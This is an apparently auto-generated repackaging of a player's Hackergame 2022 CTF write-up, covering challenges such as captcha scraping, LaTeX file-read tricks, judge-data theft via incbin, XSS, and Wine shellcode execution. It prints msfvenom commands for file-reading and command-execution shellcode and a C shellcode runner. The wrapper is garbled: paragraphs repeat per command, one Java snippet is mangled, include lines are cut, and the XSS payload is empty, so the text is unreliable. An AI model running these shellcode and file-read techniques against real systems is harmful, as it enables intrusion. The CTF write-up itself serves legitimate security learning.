# Hackergame 2022 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-541353D9F692C005`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/mariodon/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/mariodon/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

~~又是一年 Hackergame，题目依然高质量，依然对萌新友好，各种梗也依然玩得飞起。~~ 今年做出的题目比去年多了，名次和分数也有提高，一样也学到了不少东西，总之就是很开心（

## Concept

~~又是一年 Hackergame，题目依然高质量，依然对萌新友好，各种梗也依然玩得飞起。~~ 今年做出的题目比去年多了，名次和分数也有提高，一样也学到了不少东西，总之就是很开心（

## Objective

Reproduce the documented solution for Hackergame 2022 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HeiLang
- Xcaptcha
- 猜数字
- 猜数字 (command 2)

## Tools

python, pwntools, strings, file, x64dbg, git

## Phases

### analysis: HeiLang

写一个转换脚本，将赋值部分转回标准大蟒蛇语言。

```python
f = open('data.txt', 'r')
f2 = open('data_cleaned.txt', 'w')
for line in f:
    line = line.strip()
    left, right = line.split('[')[1].split(']')
    left = [int(word.strip()) for word in left.split('|')]
    right = right.split(' = ')[1]
    for num in left:
        f2.write(f'a[{num}] = {right}\n')
```

### analysis: Xcaptcha

本来想写 User Script 的，~~出于对 js 的抵制~~还是 requests + Beautiful Soup 吧。

```python
from bs4 import BeautifulSoup
import requests

TOKEN = ''

s = requests.Session()

s.get('http://{target_ip}:10047/xcaptcha', params={'token': TOKEN})
r = s.get('http://{target_ip}:10047/xcaptcha')

soup = BeautifulSoup(r.text, features='html.parser')

ans = []

for div in soup.find_all('div', {'class': 'form-group'}):
    q = div.label.text.split(' 的结果是？')[0]
    op1, op2 = q.split('+')
    ans.append(int(op1) + int(op2))

r = s.post('http://{target_ip}:10047/xcaptcha', data={'captcha1': ans[0], 'captcha2': ans[1], 'captcha3': ans[2],})

print(r.text)
```

### analysis: 猜数字

阅读源代码，找到判断逻辑。 那么有没有一个数字能同时让 isLess 和 isMore 不成立呢，那就只有 NaN 了。 前端输入不了字母，手动发个请求吧。

```java
var isLess = guess  this.number + 1e-6 / 2;
var isPassed = !isLess && !isMore;
```

### analysis: 猜数字 (command 2)

阅读源代码，找到判断逻辑。 那么有没有一个数字能同时让 isLess 和 isMore 不成立呢，那就只有 NaN 了。 前端输入不了字母，手动发个请求吧。

Documented artifact:
NaN

### analysis: LaTeX 机器人

上一次用 LaTex 还是上一次呢。回想起当初学 LaTex 也是我一时兴起，想为考试自己准备一张~~精致的~~ Formula Sheet。 而如今 LaTeX 的基本语法都忘了。。。 第一问使用 \<REDACTED_FLAG> 就能读，一开始没搜到搞复杂了。。。 第二问有特殊符号，用 \input 会报错。 后来查到可以用 \catcode 重写字符种类。

Documented artifact:
\newread\myread
\openin\myread=/flag1
\read\myread to \command

\myread

### analysis: LaTeX 机器人 (command 2)

上一次用 LaTex 还是上一次呢。回想起当初学 LaTex 也是我一时兴起，想为考试自己准备一张~~精致的~~ Formula Sheet。 而如今 LaTeX 的基本语法都忘了。。。 第一问使用 \<REDACTED_FLAG> 就能读，一开始没搜到搞复杂了。。。 第二问有特殊符号，用 \input 会报错。 后来查到可以用 \catcode 重写字符种类。

Documented artifact:
\catcode`#=12  \catcode`_=12  \<REDACTED_FLAG>

### analysis: 无法 AC 的题目

静态数据没设置权限，直接读就可以。

```c
#include 

int main()
{
    return system("cat ./data/static.out");
}
```

### analysis: 动态数据

阅读判题脚本发现生成的动态数据权限会改成 700，直接读是行不通了。 然而编译时并没有用 runner 账户，也就是说执行 gcc 的账户就是生成数据的账户，猜测有办法在编译过程中将数据嵌入程序。 搜到这个库能将文本文件内容作为变量嵌入源码，那就用他了。 剩下的只需要根据输入判断输出的内容了。因为判题顺序是已知的，这里我偷懒用了状态文件来决定输出。

```c
#include 
// 这里曾经有接近500行的 incbin.h

INCTXT(StaticAns, "./data/static.out");
INCTXT(Dynamic0Ans, "./data/dynamic0.out");
INCTXT(Dynamic1Ans, "./data/dynamic1.out");
INCTXT(Dynamic2Ans, "./data/dynamic2.out");
INCTXT(Dynamic3Ans, "./data/dynamic3.out");
INCTXT(Dynamic4Ans, "./data/dynamic4.out");

int get_state()
{
    if (fopen("./temp/state_0", "r") == NULL)
    {
        return 0;
    }
    if (fopen("./temp/state_1", "r") == NULL)
    {
        return 1;
    }
    if (fopen("./temp/state_2", "r") == NULL)
    {
        return 2;
    }
    if (fopen("./temp/state_3", "r") == NULL)
    {
        return 3;
    }
    if (fopen("./temp/state_4", "r") == NULL)
    {
        return 4;
    }
    if (fopen("./temp/state_5", "r") == NULL)
    {
        return 5;
    }
    exit(1);
}

int write_state(int state)
{
    char filename[100];
    sprintf(filename, "./temp/state_%d", state);

    FILE *fp = fopen(filename, "w");

    if (fp == NULL)
    {
        exit(2);
    }

    fclose(fp);
}

int main()
{
    int state = get_state();
    switch (state)
    {
        case 0:
            printf("%s", gStaticAnsData);
            break;
        case 1:
            printf("%s", gDynamic0AnsData);
            break;        
        case 2:
            printf("%s", gDynamic1AnsData);
            break;
        case 3:
            printf("%s", gDynamic2AnsData);
            break;  
        case 4:
            printf("%s", gDynamic3AnsData);
            break;
        case 5:
            printf("%s", gDynamic4AnsData);
            break;
    }

    write_state(state);
    return 0;
}
```

### analysis: 微积分计算小练习

看题目附件能知道是考察 xss。 找了个 xss cheatsheet 一个个试，发现 img onerror 的方式是有效的。 把下面当作姓名提交，再让 xss bot 去访问即可。

Documented artifact:

### analysis: 杯窗鹅影

看到第二问需要任意命令执行，搜了一下 wine 里能直接调用 linux 的 syscall，自然而然想到可以写段汇编直接让程序直接去跑。 然而不知道我本地的 mingw gcc 有什么问题，inline asm 会报各种奇怪的错，最后采取跑 shell code 的方式。 shell code 则用 ~~大家都爱的~~ msfvenom 生成，pwntools 生成的会 segfault，不高兴查了（ 阅读文件： 执行文件： Windows shell code copypasta: 后来知道第一问可以直接 fopen，第二问可以直接 ExecuteProcess，不乐（

```bash
msfvenom -p linux/x86/read_file PATH=/flag1 -f c
```

### analysis: 杯窗鹅影 (command 2)

看到第二问需要任意命令执行，搜了一下 wine 里能直接调用 linux 的 syscall，自然而然想到可以写段汇编直接让程序直接去跑。 然而不知道我本地的 mingw gcc 有什么问题，inline asm 会报各种奇怪的错，最后采取跑 shell code 的方式。 shell code 则用 ~~大家都爱的~~ msfvenom 生成，pwntools 生成的会 segfault，不高兴查了（ 阅读文件： 执行文件： Windows shell code copypasta: 后来知道第一问可以直接 fopen，第二问可以直接 ExecuteProcess，不乐（

```bash
msfvenom -p linux/x64/exec CMD=/readflag -f c
```

### analysis: 杯窗鹅影 (command 3)

看到第二问需要任意命令执行，搜了一下 wine 里能直接调用 linux 的 syscall，自然而然想到可以写段汇编直接让程序直接去跑。 然而不知道我本地的 mingw gcc 有什么问题，inline asm 会报各种奇怪的错，最后采取跑 shell code 的方式。 shell code 则用 ~~大家都爱的~~ msfvenom 生成，pwntools 生成的会 segfault，不高兴查了（ 阅读文件： 执行文件： Windows shell code copypasta: 后来知道第一问可以直接 fopen，第二问可以直接 ExecuteProcess，不乐（

```c
#include 

int main()
{
    unsigned char code[] = {};
    
    SYSTEM_INFO system_info;
    GetSystemInfo(&system_info);

    int page_size = system_info.dwPageSize;

    // prepare the memory in which the machine code will be put (it's not executable yet):
    const char* buffer = VirtualAlloc(NULL, page_size, MEM_COMMIT, PAGE_READWRITE);

    // copy the machine code into that memory:
    memcpy(buffer, code, sizeof(code));

    // mark the memory as executable:
    DWORD dummy;
    VirtualProtect(buffer, sizeof(code), PAGE_EXECUTE_READ, &dummy);

    // interpret the beginning of the (now) executable memory as the entry
    // point of a function taking no arguments and returning a 4-byte int:
    int ret = ((int(*)())buffer)();

    // free the executable memory:
    VirtualFree(buffer, 0, MEM_RELEASE);

    return ret;
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/mariodon/README.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/mariodon/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
